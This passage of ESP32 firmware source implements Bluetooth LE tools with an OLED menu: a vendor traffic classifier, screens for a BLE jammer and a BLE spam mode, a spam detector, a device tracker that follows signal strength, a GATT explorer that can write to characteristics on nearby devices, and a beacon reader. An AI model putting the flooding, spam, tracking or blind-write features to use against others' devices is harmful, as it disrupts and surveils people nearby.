  {0x0E41, 18}, {0x0065, 19}, {0x0002, 20}, {0x000A, 21}, {0x00D7, 21},
  {0x0059, 22}, {0x02E5, 23}, {0x022B, 23}, {0x03E0, 24}, {0x00CC, 25},
  {0x08A9, 26}, {0x02E0, 26}, {0x079A, 27}, {0x05A7, 27}, {0x08CA, 28},
  {0x05E3, 29}, {0x0A12, 30}, {0x0267, 31}, {0x02A3, 32}, {0x0702, 34},
  {0x09A5, 34}, {0x0916, 35}, {0x0B23, 36}, {0x068E, 37}, {0x0757, 38},
  {0x0838, 39}
};
constexpr uint8_t BLE_BRAND_ID_COUNT =
    (uint8_t)(sizeof(BLE_BRAND_IDS) / sizeof(BLE_BRAND_IDS[0]));

const char* const BLE_BRAND_NAMES[BLE_BRAND_COUNT] = {
  "Other", "Apple", "Microsoft", "Google", "Samsung", "Xiaomi",
  "Huawei", "Sony", "JBL", "Bose", "Garmin", "Amazfit",
  "Logitech", "Nintendo", "Tile", "Dyson", "LG", "Lenovo",
  "ASUS", "HP", "Intel", "Qualcomm", "Nordic", "Espressif",
  "Tesla", "Beats", "Vivo", "Oppo", "Realme", "OnePlus",
  "Honor", "ZTE", "Meizu", "Motorola", "Anker", "Baseus",
  "Ugreen", "Edifier", "QCY", "Haylou"
};

const char* bleBrandName(uint8_t brand) {
  if (brand >= BLE_BRAND_COUNT) brand = 0;
  return BLE_BRAND_NAMES[brand];
}

uint8_t bleBrandOfCid(uint16_t cid) {
  for (uint8_t i = 0; i < BLE_BRAND_ID_COUNT; i++) {
    if (BLE_BRAND_IDS[i].cid == cid) return BLE_BRAND_IDS[i].brand;
  }
  return 0;
}

// Walk the advertising payload once and return the vendor brand id.
uint8_t bleBrandFromPayload(const uint8_t* p, size_t len) {
  if (p == nullptr || len < 3) return 0;

  uint8_t i = 0;
  while ((size_t)i + 1 < len) {
    uint8_t elen = p[i];
    if (elen == 0) break;
    if ((size_t)i + 1 + elen > len) break;

    uint8_t type = p[i + 1];
    const uint8_t* d = p + i + 2;
    uint8_t dlen = (uint8_t)(elen - 1);

    if (type == 0xFF && dlen >= 2) {
      uint16_t cid = (uint16_t)d[0] | ((uint16_t)d[1] << 8);
      uint8_t brand = bleBrandOfCid(cid);
      if (brand != 0) return brand;
    } else if (type == 0x16 && dlen >= 2) {
      uint16_t uuid = (uint16_t)d[0] | ((uint16_t)d[1] << 8);
      if (uuid == 0xFE2C) return 3;     // Google Fast Pair
    }

    i = (uint8_t)(i + elen + 1);
  }
  return 0;
}

// Legacy summary classifier used by the traffic counters.
uint8_t bleClassifyVendor(const uint8_t* p, size_t len) {
  uint8_t brand = bleBrandFromPayload(p, len);
  if (brand == 1) return 1;
  if (brand == 2) return 2;
  if (brand == 3) return 3;
  if (brand == 4) return 4;
  return 0;
}

class BleVendorCallbacks : public BLEAdvertisedDeviceCallbacks {
public:
  void onResult(BLEAdvertisedDevice dev) override {
    uint8_t kind = bleClassifyVendor(dev.getPayload(),
                                     dev.getPayloadLength());
    uint8_t brand = bleBrandFromPayload(dev.getPayload(),
                                        dev.getPayloadLength());
    portENTER_CRITICAL(&bleMux);
    bleVendTotal++;
    bleVendPktAcc++;
    bleBrandHits[brand]++;
    if (kind == 1) bleVendApple++;
    else if (kind == 2) bleVendMs++;
    else if (kind == 3) bleVendGoogle++;
    else if (kind == 4) bleVendSamsung++;
    else bleVendOther++;
    portEXIT_CRITICAL(&bleMux);
  }
};
BleVendorCallbacks bleVendorCallbacks;

void bleVendorReset() {
  portENTER_CRITICAL(&bleMux);
  bleVendTotal = 0; bleVendApple = 0; bleVendMs = 0;
  bleVendGoogle = 0; bleVendSamsung = 0; bleVendOther = 0;
  bleVendPktAcc = 0;
  for (uint8_t i = 0; i < BLE_BRAND_COUNT; i++) bleBrandHits[i] = 0;
  portEXIT_CRITICAL(&bleMux);
  bleVendPps = 0;
  bleVendTick = millis();
}

void bleVendorStart() {
  if (!bleStart()) {
    showMessage("BLE ERROR", "init failed", "try reboot", MODE_BLE_MENU, 1800);
    return;
  }

  bleVendorReset();
  bleScanStartWith(&bleVendorCallbacks);

  wtPhase = 1;
  uiDirty = true;
  Serial.println("BLE vendor monitor: scanning");
}

void serviceBleVendor() {
  if (wtPhase != 1) return;

  uint32_t now = millis();
  uint32_t dt = (uint32_t)(now - bleVendTick);
  if (dt >= 500) {                    // 2 refreshes per second, never blocks
    bleVendTick = now;
    uint32_t acc;
    portENTER_CRITICAL(&bleMux);
    acc = bleVendPktAcc;
    bleVendPktAcc = 0;
    portEXIT_CRITICAL(&bleMux);

    uint32_t pps = (acc * 1000u) / dt;
    bleVendPps = (uint16_t)(pps > 0xFFFF ? 0xFFFF : pps);
  }
}

void handleBleVendorKey(char key) {
  if (key == '#') {
    bleVendorReset();
    uiDirty = true;
  }
}

// ---------------------------------------------------------------------------
// BLE screens
// ---------------------------------------------------------------------------
void drawBleMenuScreen() {
  beginFrame();

  char title[24];
  snprintf(title, sizeof(title), "Bluetooth %u/%u",
           (unsigned)(bleMenuIndex + 1), (unsigned)WT_BLE_COUNT);
  drawHeader(title);

  listWindow(WT_BLE_COUNT, bleMenuIndex, WT_MENU_ROWS, &bleMenuTop);

  for (uint8_t r = 0; r < WT_MENU_ROWS; r++) {
    uint8_t index = (uint8_t)(bleMenuTop + r);
    if (index >= WT_BLE_COUNT) break;

    char line[32];
    snprintf(line, sizeof(line), "%u %s", (unsigned)(index + 1),
             wtName((uint8_t)(WT_WIFI_COUNT + index)));
    drawRow(11 + (int16_t)r * 9, line, index == bleMenuIndex);
  }

  printFooter("A/B #run *out 1-8");
}

void drawBleJammerScreen() {
  beginFrame();

  if (wtPhase == 0) {
    drawHeader("BLE JAMMER");
    display.setCursor(0, 14); display.print("Flood BLE adv 2.4G");
    display.setCursor(0, 26); display.print("Random MAC + data");
    printFooter("# start  *exit");
    return;
  }

  drawHeader("BLE JAMMER");

  char big[16];
  snprintf(big, sizeof(big), "%lu", (unsigned long)bleSent);
  printCentered(big, 12, 2);

  char line[28];
  snprintf(line, sizeof(line), "MAC %02X%02X%02X%02X%02X%02X",
           bleMac[0], bleMac[1], bleMac[2], bleMac[3], bleMac[4], bleMac[5]);
  display.setCursor(0, 32); display.print(line);

  snprintf(line, sizeof(line), "Cyc %lu E%lu",
           (unsigned long)bleCycles, (unsigned long)bleErrors);
  display.setCursor(0, 44); display.print(line);
  printFooter("# stop  *exit");
}

void drawBleSpamScreen() {
  beginFrame();

  if (wtPhase == 0) {
    if (bleSpamOtherMenu) {
      drawHeader("BLE SPAM: OTHER");
      listWindow(BLE_OTHER_COUNT, bleOtherSel, WT_MENU_ROWS, &bleOtherTop);
      for (uint8_t r = 0; r < WT_MENU_ROWS; r++) {
        uint8_t idx = (uint8_t)(bleOtherTop + r);
        if (idx >= BLE_OTHER_COUNT) break;
        drawRow(11 + (int16_t)r * 9, BLE_OTHER_NAMES[idx],
                idx == bleOtherSel);
      }
      printFooter("A/B #start *back");
      return;
    }

    drawHeader("BLE SPAM MODE");
    listWindow(BLE_SPAM_MODE_COUNT, wtSel, VISIBLE_ITEMS, &bleSpamTop);
    for (uint8_t r = 0; r < VISIBLE_ITEMS; r++) {
      uint8_t idx = (uint8_t)(bleSpamTop + r);
      if (idx >= BLE_SPAM_MODE_COUNT) break;
      drawRow(11 + (int16_t)r * 9, bleSpamModeName(idx), idx == wtSel);
    }
    printFooter("A/B  #start  *exit");
    return;
  }

  drawHeader("BLE SPAM");

  char big[16];
  snprintf(big, sizeof(big), "%lu", (unsigned long)bleSent);
  printCentered(big, 12, 2);

  char line[28];
  snprintf(line, sizeof(line), "Mode: %.14s", bleSpamModeLabel());
  display.setCursor(0, 32); display.print(line);

  snprintf(line, sizeof(line), "MAC %02X%02X%02X%02X%02X%02X",
           bleMac[0], bleMac[1], bleMac[2], bleMac[3], bleMac[4], bleMac[5]);
  display.setCursor(0, 44); display.print(line);
  printFooter("# stop  *exit");
}

void drawBleDetectorScreen() {
  beginFrame();

  bool alarm = (bleAlarmUntil > millis());
  drawHeader(alarm ? "SPAM DETECTED!"
                   : "BLE DETECTOR");

  char line[30];
  snprintf(line, sizeof(line), "A:%lu S:%lu F:%lu",
           (unsigned long)bleCntApple, (unsigned long)bleCntSwift,
           (unsigned long)bleCntFast);
  display.setCursor(0, 11); display.print(line);

  snprintf(line, sizeof(line), "Packets: %lu", (unsigned long)bleScanTotal);
  display.setCursor(0, 21); display.print(line);

  BleHit snap[3];
  uint8_t snapCount = 0;

  portENTER_CRITICAL(&bleMux);
  uint8_t total = bleHitCount;
  uint8_t idx = bleHitHead;
  for (uint8_t n = 0; n < total && snapCount < 3; n++) {
    idx = (uint8_t)((idx + BLE_HIT_MAX - 1) % BLE_HIT_MAX);
    snap[snapCount++] = bleHits[idx];
  }
  portEXIT_CRITICAL(&bleMux);

  for (uint8_t n = 0; n < snapCount; n++) {
    char mac[8];
    snprintf(mac, sizeof(mac), "%02X%02X%02X",
             snap[n].mac[0], snap[n].mac[1], snap[n].mac[2]);
    char k = (snap[n].kind == 1) ? 'A' : ((snap[n].kind == 2) ? 'S' : 'F');
    snprintf(line, sizeof(line), "%c %s  %d", k, mac, (int)snap[n].rssi);
    display.setCursor(0, 30 + (int16_t)n * 9);
    display.print(line);
  }

  if (snapCount == 0) {
    display.setCursor(0, 34);
    display.print(wtPhase == 1 ? "Scanning..."
                               : "Idle");
  }
  printFooter("# stop  *exit");
}

void drawBleScannerScreen() {
  beginFrame();

  char title[24];
  snprintf(title, sizeof(title), "BLE SCAN %u",
           (unsigned)bleDevCount);
  drawHeader(title);

  BleDeviceInfo snap[BLE_DEV_MAX];
  uint8_t n = 0;

  portENTER_CRITICAL(&bleDevMux);
  n = bleDevCount;
  if (n > BLE_DEV_MAX) n = BLE_DEV_MAX;
  if (n > 0) memcpy(snap, bleDevList, (size_t)n * sizeof(BleDeviceInfo));
  portEXIT_CRITICAL(&bleDevMux);

  if (n == 0) {
    display.setCursor(0, 20); display.print("Scanning BLE...");
    display.setCursor(0, 34); display.print("Please wait");
    printFooter("A/B #clr *exit");
    return;
  }

  if (wtSel >= n) wtSel = (uint8_t)(n - 1);

  listWindow(n, wtSel, 5, &wtTop);
  for (uint8_t r = 0; r < 5; r++) {
    uint8_t index = (uint8_t)(wtTop + r);
    if (index >= n) break;

    char label[13];
    if (snap[index].name[0] != '\0') {
      strncpy(label, snap[index].name, 12);
      label[12] = '\0';
    } else {
      snprintf(label, sizeof(label), "%02X%02X%02X%02X%02X%02X",
               snap[index].mac[0], snap[index].mac[1], snap[index].mac[2],
               snap[index].mac[3], snap[index].mac[4], snap[index].mac[5]);
    }

    char line[24];
    snprintf(line, sizeof(line), "%-12s%4d", label, (int)snap[index].rssi);
    drawRow(11 + (int16_t)r * 9, line, index == wtSel);
  }
  printFooter("A/B #clr *exit");
}

void drawBleTrackerScreen() {
  beginFrame();

  if (wtPhase == 0) {
    drawHeader("BLE RADAR: pick");

    BleDeviceInfo snap[BLE_DEV_MAX];
    uint8_t n = 0;
    portENTER_CRITICAL(&bleDevMux);
    n = bleDevCount;
    if (n > BLE_DEV_MAX) n = BLE_DEV_MAX;
    if (n > 0) memcpy(snap, bleDevList, (size_t)n * sizeof(BleDeviceInfo));
    portEXIT_CRITICAL(&bleDevMux);

    if (n == 0) {
      display.setCursor(0, 20); display.print("Scanning BLE...");
      display.setCursor(0, 34); display.print("Please wait");
      printFooter("A/B #track *exit");
      return;
    }

    if (wtSel >= n) wtSel = (uint8_t)(n - 1);
    listWindow(n, wtSel, 5, &wtTop);

    for (uint8_t r = 0; r < 5; r++) {
      uint8_t index = (uint8_t)(wtTop + r);
      if (index >= n) break;

      char label[13];
      if (snap[index].name[0] != '\0') {
        strncpy(label, snap[index].name, 12);
        label[12] = '\0';
      } else {
        snprintf(label, sizeof(label), "%02X%02X%02X%02X%02X%02X",
                 snap[index].mac[0], snap[index].mac[1], snap[index].mac[2],
                 snap[index].mac[3], snap[index].mac[4], snap[index].mac[5]);
      }
      char line[24];
      snprintf(line, sizeof(line), "%-12s%4d", label, (int)snap[index].rssi);
      drawRow(11 + (int16_t)r * 9, line, index == wtSel);
    }
    printFooter("A/B #track *exit");
    return;
  }

  // Tracking: name on top, big dBm + proximity bar.
  char title[24];
  if (trackerName[0] != '\0') {
    strncpy(title, trackerName, 21);
    title[21] = '\0';
  } else {
    snprintf(title, sizeof(title), "%02X%02X%02X%02X%02X%02X",
             trackerMac[0], trackerMac[1], trackerMac[2],
             trackerMac[3], trackerMac[4], trackerMac[5]);
  }
  drawHeader(title);

  char big[16];
  if (trackerRssi <= -127) strcpy(big, "--");
  else snprintf(big, sizeof(big), "%d dBm", (int)trackerRssi);
  printCentered(big, 11, 3);

  const int16_t barX = 8, barY = 37, barW = 112, barH = 8;
  display.drawRect(barX, barY, barW, barH, SSD1306_WHITE);
  if (trackerRssi > -127) {
    int16_t level = (int16_t)map((int)trackerRssi, -100, -30, 0, barW - 4);
    level = constrain(level, 0, barW - 4);
    if (level > 0) display.fillRect(barX + 2, barY + 2, level, barH - 4,
                                    SSD1306_WHITE);
  }

  char line[28];
  if (trackerMin <= -127 || trackerMax <= -127) {
    strcpy(line, "Min --  Max --");
  } else {
    snprintf(line, sizeof(line), "Min %d  Max %d  %s",
             (int)trackerMin, (int)trackerMax,
             (trackerRssi > -60) ? "NEAR" : "FAR");
  }
  display.setCursor(0, 47); display.print(line);
  printFooter("A/B dev #list *exit");
}

static uint8_t vendorPct(uint32_t part, uint32_t total) {
  return total ? (uint8_t)((part * 100u) / total) : 0;
}

void drawBleVendorScreen() {
  beginFrame();
  drawHeader("BLE TRAFFIC");

  // Compact hint inside the white title bar (size 1, right aligned).
  display.setTextSize(1);
  display.setTextColor(SSD1306_BLACK);
  display.setCursor(SCREEN_WIDTH - 6 * 6 - 2, 1);
  display.print("#reset");
  display.setTextColor(SSD1306_WHITE);

  uint32_t total = bleVendTotal;

  char line[28];
  snprintf(line, sizeof(line), "PPS %u  Total %lu",
           (unsigned)bleVendPps, (unsigned long)total);
  display.setCursor(0, 11); display.print(line);

  snprintf(line, sizeof(line), "Apple %u%%  MS %u%%",
           (unsigned)vendorPct(bleVendApple, total),
           (unsigned)vendorPct(bleVendMs, total));
  display.setCursor(0, 21); display.print(line);

  snprintf(line, sizeof(line), "Google %u%%  Sam %u%%",
           (unsigned)vendorPct(bleVendGoogle, total),
           (unsigned)vendorPct(bleVendSamsung, total));
  display.setCursor(0, 31); display.print(line);

  // Top brand from the 26-entry database (snapshot under the BLE mutex).
  uint32_t hits[BLE_BRAND_COUNT];
  portENTER_CRITICAL(&bleMux);
  for (uint8_t i = 0; i < BLE_BRAND_COUNT; i++) hits[i] = bleBrandHits[i];
  portEXIT_CRITICAL(&bleMux);

  uint8_t seen = 0, top = 0;
  for (uint8_t i = 1; i < BLE_BRAND_COUNT; i++) {
    if (hits[i] > 0) seen++;
    if (hits[i] > hits[top]) top = i;
  }

  snprintf(line, sizeof(line), "Top %.11s %u%%",
           bleBrandName(top), (unsigned)vendorPct(hits[top], total));
  display.setCursor(0, 41); display.print(line);

  snprintf(line, sizeof(line), "Other %u%%  Brands %u",
           (unsigned)vendorPct(bleVendOther, total), (unsigned)seen);
  display.setCursor(0, 51); display.print(line);
}

// ---------------------------------------------------------------------------
// BLE menu entry
// ---------------------------------------------------------------------------
void enterBleMenu() {
  stopReceiver();
  ELECHOUSE_cc1101.setSidle();
  wirelessRadioOff();

  bleMenuIndex = 0;
  bleMenuTop = 0;
  bleDigitNav.lastDigit = 0;
  bleDigitNav.lastMs = 0;
  setMode(MODE_BLE_MENU);
  Serial.println("Bluetooth tools menu");
}

// ===========================================================================
// 7. BLE GATT Service Explorer
// ===========================================================================
static const char* gattServiceName(uint16_t u) {
  switch (u) {
    case 0x1800: return "GAP";
    case 0x1801: return "GATT";
    case 0x180A: return "DevInfo";
    case 0x180D: return "Heart";
    case 0x180F: return "Battery";
    case 0x1812: return "HID";
    case 0x181A: return "EnvSense";
    case 0x181C: return "UserData";
    case 0xFEAA: return "Eddystone";
    case 0xFCD2: return "BTHome";
    default:     return nullptr;
  }
}

static const char* gattCharName(uint16_t u) {
  switch (u) {
    case 0x2A00: return "Name";
    case 0x2A01: return "Appearance";
    case 0x2A05: return "SvcChanged";
    case 0x2A06: return "AlertLevel";
    case 0x2A19: return "Battery%";
    case 0x2A24: return "Model";
    case 0x2A25: return "Serial";
    case 0x2A26: return "Firmware";
    case 0x2A27: return "HwRev";
    case 0x2A28: return "SwRev";
    case 0x2A29: return "Vendor";
    case 0x2A37: return "HeartRate";
    case 0x2A6E: return "Temp";
    case 0x2A6F: return "Humidity";
    case 0x2A9D: return "Weight";
    case 0x2AB3: return "PeakAccel";
    default:     return nullptr;
  }
}

static void gattUuidText(BLEUUID u, char* out, size_t size) {
  if (size == 0) return;
  if (u.bitSize() == 16) {
    snprintf(out, size, "0x%04X",
             (unsigned)u.getNative()->uuid.uuid16);
  } else {
    std::string s = u.toString();
    copyText(out, size, s.c_str());
  }
}

void bleGattDisconnect() {
  gattPending = false;
  gattNotifyIdx = -1;
  gattItemCount = 0;
  if (gattClient != nullptr) {
    if (gattClient->isConnected()) gattClient->disconnect();
    delete gattClient;
    gattClient = nullptr;
  }
}

static void gattFillItem(uint8_t idx, uint8_t isChar, uint8_t props,
                         BLEUUID uuid) {
  GattItem& item = gattItems[idx];
  item.isChar = isChar;
  item.props = props;
  item.uuid16 = (uuid.bitSize() == 16)
                    ? uuid.getNative()->uuid.uuid16 : 0;

  char uuidText[22];
  if (item.uuid16 != 0) {
    const char* nm = isChar ? gattCharName(item.uuid16)
                            : gattServiceName(item.uuid16);
    if (nm != nullptr) snprintf(item.text, sizeof(item.text), "%s %04X",
                                nm, (unsigned)item.uuid16);
    else snprintf(item.text, sizeof(item.text), "0x%04X",
                  (unsigned)item.uuid16);
  } else {
    gattUuidText(uuid, uuidText, sizeof(uuidText));
    snprintf(item.text, sizeof(item.text), "%.21s", uuidText);
  }
}

static void gattFormatValue(const uint8_t* data, size_t len) {
  static const char HEXD[] = "0123456789ABCDEF";
  if (data == nullptr || len == 0) {
    strcpy(gattValue, "V:empty");
    return;
  }
  size_t n = len > 10 ? 10 : len;
  size_t o = 0;
  gattValue[o++] = 'V';
  gattValue[o++] = ':';
  for (size_t i = 0; i < n && o + 3 < sizeof(gattValue); i++) {
    gattValue[o++] = HEXD[data[i] >> 4];
    gattValue[o++] = HEXD[data[i] & 0x0F];
  }
  gattValue[o] = '\0';
}

static void gattNotifyCb(BLERemoteCharacteristic* chr, uint8_t* data,
                         size_t len, bool isNotify) {
  (void)chr;
  (void)isNotify;
  gattFormatValue(data, len);
  gattDirty = true;
}

static void gattEnumerate() {
  gattItemCount = 0;
  gattHasBattery = false;
  gattBattery = 0;
  gattNotifyIdx = -1;
  strcpy(gattValue, "V:-");

  if (gattClient == nullptr || !gattClient->isConnected()) return;

  std::map<std::string, BLERemoteService*>* services =
      gattClient->getServices();
  if (services == nullptr) return;

  for (auto it = services->begin();
       it != services->end() && gattItemCount < GATT_MAX; ++it) {
    BLERemoteService* svc = it->second;
    if (svc == nullptr) continue;

    uint8_t svcIdx = gattItemCount++;
    gattChars[svcIdx] = nullptr;
    gattFillItem(svcIdx, 0, 0, svc->getUUID());

    std::map<std::string, BLERemoteCharacteristic*>* chars =
        svc->getCharacteristics();
    if (chars == nullptr) continue;

    for (auto ci = chars->begin();
         ci != chars->end() && gattItemCount < GATT_MAX; ++ci) {
      BLERemoteCharacteristic* chr = ci->second;
      if (chr == nullptr) continue;

      uint8_t idx = gattItemCount++;
      gattChars[idx] = chr;
      uint8_t props = 0;
      if (chr->canRead()) props |= 0x02;
      if (chr->canWrite() || chr->canWriteNoResponse()) props |= 0x0C;
      if (chr->canNotify()) props |= 0x10;
      gattFillItem(idx, 1, props, chr->getUUID());

      if (gattItems[idx].uuid16 == 0x2A19 && chr->canRead()) {
        std::string v = chr->readValue();
        if (!v.empty()) {
          gattBattery = (uint8_t)v[0];
          gattHasBattery = true;
        }
      }
    }
  }
}

void bleGattStart() {
  bleGattDisconnect();
  if (!bleStart()) {
    showMessage("BLE ERROR", "init failed", "try reboot", MODE_BLE_MENU, 1800);
    return;
  }

  bleScannerReset();
  wtSel = 0; wtTop = 0;
  gattSel = 0; gattTop = 0;
  gattItemCount = 0;
  strcpy(gattValue, "V:-");

  bleScanStartWith(&bleScannerCallbacks);

  wtPhase = 0;
  uiDirty = true;
  Serial.println("BLE GATT: pick device");
}

void bleGattConnect(uint8_t index) {
  uint8_t mac[6];
  uint8_t type = 0;
  char name[20];

  portENTER_CRITICAL(&bleDevMux);
  if (index >= bleDevCount) {
    portEXIT_CRITICAL(&bleDevMux);
    return;
  }
  memcpy(mac, bleDevList[index].mac, 6);
  type = bleDevList[index].addrType;
  copyText(name, sizeof(name), bleDevList[index].name);
  portEXIT_CRITICAL(&bleDevMux);

  if (bleScanActive) {
    BLEScan* scan = BLEDevice::getScan();
    if (scan != nullptr) scan->stop();
    bleScanActive = false;
  }

  memcpy(gattPendingMac, mac, 6);
  gattPendingType = type;
  copyText(gattDevName, sizeof(gattDevName), name);
  gattPending = true;
  gattPendingAt = millis() + 150;    // let the "connecting" frame paint first
  wtPhase = 1;
  uiDirty = true;
  Serial.printf("GATT: connect %02X:%02X:%02X:%02X:%02X:%02X type=%u\n",
                mac[0], mac[1], mac[2], mac[3], mac[4], mac[5],
                (unsigned)type);
}

void serviceBleGatt() {
  if (gattPending) {
    if (!timeReached(gattPendingAt)) return;
    gattPending = false;

    gattClient = BLEDevice::createClient();
    if (gattClient == nullptr) {
      strcpy(gattValue, "V:no client");
      wtPhase = 0;
      uiDirty = true;
      return;
    }

    bool ok = gattClient->connect(BLEAddress(gattPendingMac),
                                  (esp_ble_addr_type_t)gattPendingType);
    if (!ok) {
      bleGattDisconnect();
      strcpy(gattValue, "V:connect fail");
      wtPhase = 0;
      uiDirty = true;
      Serial.println("GATT: connect failed");
      return;
    }

    gattClient->setMTU(64);
    gattEnumerate();
    gattSel = 0; gattTop = 0;
    wtPhase = 2;
    uiDirty = true;
    Serial.printf("GATT: %u items\n", (unsigned)gattItemCount);
    return;
  }

  if (wtPhase == 0) {
    if ((uint32_t)(millis() - wtUiTick) >= 300) {
      wtUiTick = millis();
      uiDirty = true;
    }
    return;
  }

  if (wtPhase != 2) return;
  if (gattDirty) {
    gattDirty = false;
    uiDirty = true;
  }
  if ((uint32_t)(millis() - wtUiTick) >= 500) {
    wtUiTick = millis();
    uiDirty = true;
  }
}

void drawBleGattScreen() {
  beginFrame();

  if (wtPhase == 0) {
    drawHeader("GATT: pick device");

    BleDeviceInfo snap[BLE_DEV_MAX];
    uint8_t n = 0;
    portENTER_CRITICAL(&bleDevMux);
    n = bleDevCount;
    if (n > BLE_DEV_MAX) n = BLE_DEV_MAX;
    if (n > 0) memcpy(snap, bleDevList, (size_t)n * sizeof(BleDeviceInfo));
    portEXIT_CRITICAL(&bleDevMux);

    if (n == 0) {
      display.setCursor(0, 20); display.print("Scanning BLE...");
      printFooter("A/B #conn *exit");
      return;
    }

    if (wtSel >= n) wtSel = (uint8_t)(n - 1);
    listWindow(n, wtSel, 5, &wtTop);
    for (uint8_t r = 0; r < 5; r++) {
      uint8_t index = (uint8_t)(wtTop + r);
      if (index >= n) break;

      char label[13];
      if (snap[index].name[0] != '\0') {
        snprintf(label, sizeof(label), "%.12s", snap[index].name);
      } else {
        snprintf(label, sizeof(label), "%02X%02X%02X%02X%02X%02X",
                 snap[index].mac[0], snap[index].mac[1], snap[index].mac[2],
                 snap[index].mac[3], snap[index].mac[4], snap[index].mac[5]);
      }
      char line[24];
      snprintf(line, sizeof(line), "%-12s%4d", label, (int)snap[index].rssi);
      drawRow(11 + (int16_t)r * 9, line, index == wtSel);
    }
    printFooter("A/B #conn *exit");
    return;
  }

  if (wtPhase == 1) {
    drawHeader("GATT: connect");
    display.setCursor(0, 18);
    display.print(gattDevName[0] ? gattDevName : "Connecting...");
    display.setCursor(0, 34);
    display.print("Please wait");
    printFooter("* cancel");
    return;
  }

  char title[24];
  if (gattHasBattery)
    snprintf(title, sizeof(title), "GATT %u B:%u%%",
             (unsigned)gattItemCount, (unsigned)gattBattery);
  else
    snprintf(title, sizeof(title), "GATT items %u",
             (unsigned)gattItemCount);
  drawHeader(title);

  if (gattItemCount == 0) {
    display.setCursor(0, 22); display.print("No services");
    display.setCursor(0, 36); display.print(gattValue);
    printFooter("* exit");
    return;
  }

  if (gattSel >= gattItemCount) gattSel = (uint8_t)(gattItemCount - 1);
  listWindow(gattItemCount, gattSel, 4, &gattTop);

  for (uint8_t r = 0; r < 4; r++) {
    uint8_t index = (uint8_t)(gattTop + r);
    if (index >= gattItemCount) break;

    char flags[4] = "---";
    uint8_t p = gattItems[index].props;
    flags[0] = (p & 0x02) ? 'R' : '-';
    flags[1] = (p & 0x0C) ? 'W' : '-';
    flags[2] = (p & 0x30) ? 'N' : '-';

    char line[24];
    snprintf(line, sizeof(line), "%c%.3s %.16s",
             gattItems[index].isChar ? 'c' : 'S', flags,
             gattItems[index].text);
    drawRow(12 + (int16_t)r * 9, line, index == gattSel);
  }

  display.setCursor(0, 48);
  display.print(gattValue);
  printFooter("#read C=wr 2=ntf");
}

void handleBleGattKey(char key) {
  if (wtPhase == 0) {
    if (key == 'A') {
      if (wtSel > 0) wtSel--;
      uiDirty = true;
    } else if (key == 'B') {
      if (bleDevCount > 0 && wtSel + 1 < bleDevCount) wtSel++;
      uiDirty = true;
    } else if (key == '#' && bleDevCount > 0) {
      bleGattConnect(wtSel);
    }
    return;
  }

  if (wtPhase != 2) return;

  if (key == 'A') {
    if (gattSel > 0) gattSel--;
    uiDirty = true;
    return;
  }
  if (key == 'B') {
    if (gattSel + 1 < gattItemCount) gattSel++;
    uiDirty = true;
    return;
  }
  if (gattSel >= gattItemCount) return;

  BLERemoteCharacteristic* chr = gattChars[gattSel];
  if (chr == nullptr) return;

  if (key == '#') {
    if (chr->canRead()) {
      std::string v = chr->readValue();
      if (!v.empty())
        gattFormatValue((const uint8_t*)v.data(), v.size());
      else
        strcpy(gattValue, "V:empty");
    } else {
      strcpy(gattValue, "V:no read");
    }
    uiDirty = true;
  } else if (key == 'C') {
    if (chr->canWrite() || chr->canWriteNoResponse()) {
      chr->writeValue((uint8_t)0x01, true);
      strcpy(gattValue, "W:01");
    } else {
      strcpy(gattValue, "V:no write");
    }
    uiDirty = true;
  } else if (key == '2') {
    if (chr->canNotify()) {
      if (gattNotifyIdx == (int8_t)gattSel) {
        chr->registerForNotify(gattNotifyCb, false, true);
        gattNotifyIdx = -1;
        strcpy(gattValue, "N:off");
      } else {
        if (gattNotifyIdx >= 0 && gattChars[gattNotifyIdx] != nullptr)
          gattChars[gattNotifyIdx]->registerForNotify(gattNotifyCb, false,
                                                      true);
        chr->registerForNotify(gattNotifyCb, true, true);
        gattNotifyIdx = (int8_t)gattSel;
        strcpy(gattValue, "N:on");
      }
    } else {
      strcpy(gattValue, "V:no notify");
    }
    uiDirty = true;
  }
}

// ===========================================================================
// 8. BLE Beacon & Sensor Reader (iBeacon / Eddystone / BTHome / ATC)
// ===========================================================================
void bleBeaconReset() {
  portENTER_CRITICAL(&beaconMux);
  memset(beaconList, 0, sizeof(beaconList));
  beaconCount = 0;
  beaconHead = 0;
  beaconTotal = 0;
  beaconIbeacon = 0;
  beaconEddy = 0;
  beaconSensor = 0;
  portEXIT_CRITICAL(&beaconMux);
}

static void beaconAdd(uint8_t kind, const uint8_t* mac, int8_t rssi,
                      const char* l1, const char* l2) {
  portENTER_CRITICAL(&beaconMux);
  uint8_t idx = beaconHead;
  memcpy(beaconList[idx].mac, mac, 6);
  beaconList[idx].kind = kind;
  beaconList[idx].rssi = rssi;
  copyText(beaconList[idx].line1, sizeof(beaconList[idx].line1), l1);
  copyText(beaconList[idx].line2, sizeof(beaconList[idx].line2), l2);
  beaconHead = (uint8_t)((beaconHead + 1) % BEACON_MAX);
  if (beaconCount < BEACON_MAX) beaconCount++;
  beaconTotal++;
  if (kind == 0) beaconIbeacon++;
  else if (kind == 1) beaconEddy++;
  else beaconSensor++;
  portEXIT_CRITICAL(&beaconMux);
}

class BleBeaconCallbacks : public BLEAdvertisedDeviceCallbacks {
public:
  void onResult(BLEAdvertisedDevice dev) override;
};

void beaconParsePayload(const uint8_t* p, size_t len,
                        const uint8_t* native, int8_t rssi) {
  if (p == nullptr || native == nullptr || len < 5) return;

  uint8_t i = 0;
    while ((size_t)i + 1 < len) {
      uint8_t elen = p[i];
      if (elen == 0) break;
      if ((size_t)i + 1 + elen > len) break;

      uint8_t type = p[i + 1];
      const uint8_t* d = p + i + 2;
      uint8_t dlen = (uint8_t)(elen - 1);
      char l1[24], l2[24];

      // --- iBeacon: Apple 0x004C, subtype 0x02, length 0x15 ---------------
      if (type == 0xFF && dlen >= 25 && d[0] == 0x4C && d[1] == 0x00 &&
          d[2] == 0x02 && d[3] == 0x15) {
        snprintf(l1, sizeof(l1), "iB %02X%02X%02X%02X",
                 d[4], d[5], d[6], d[7]);
        uint16_t major = (uint16_t)((d[20] << 8) | d[21]);
        uint16_t minor = (uint16_t)((d[22] << 8) | d[23]);
        snprintf(l2, sizeof(l2), "Mj%u Mn%u %d", (unsigned)major,
                 (unsigned)minor, (int)rssi);
        beaconAdd(0, native, rssi, l1, l2);
      }

      // --- Eddystone: service data 0xFEAA --------------------------------
      else if (type == 0x16 && dlen >= 4 && d[0] == 0xAA && d[1] == 0xFE) {
        uint8_t frame = d[2];
        if (frame == 0x10 && dlen >= 5) {
          char url[24];
          size_t o = 0;
          const char* scheme = "";
          if (d[4] == 0x00) scheme = "http://www.";
          else if (d[4] == 0x01) scheme = "https://www.";
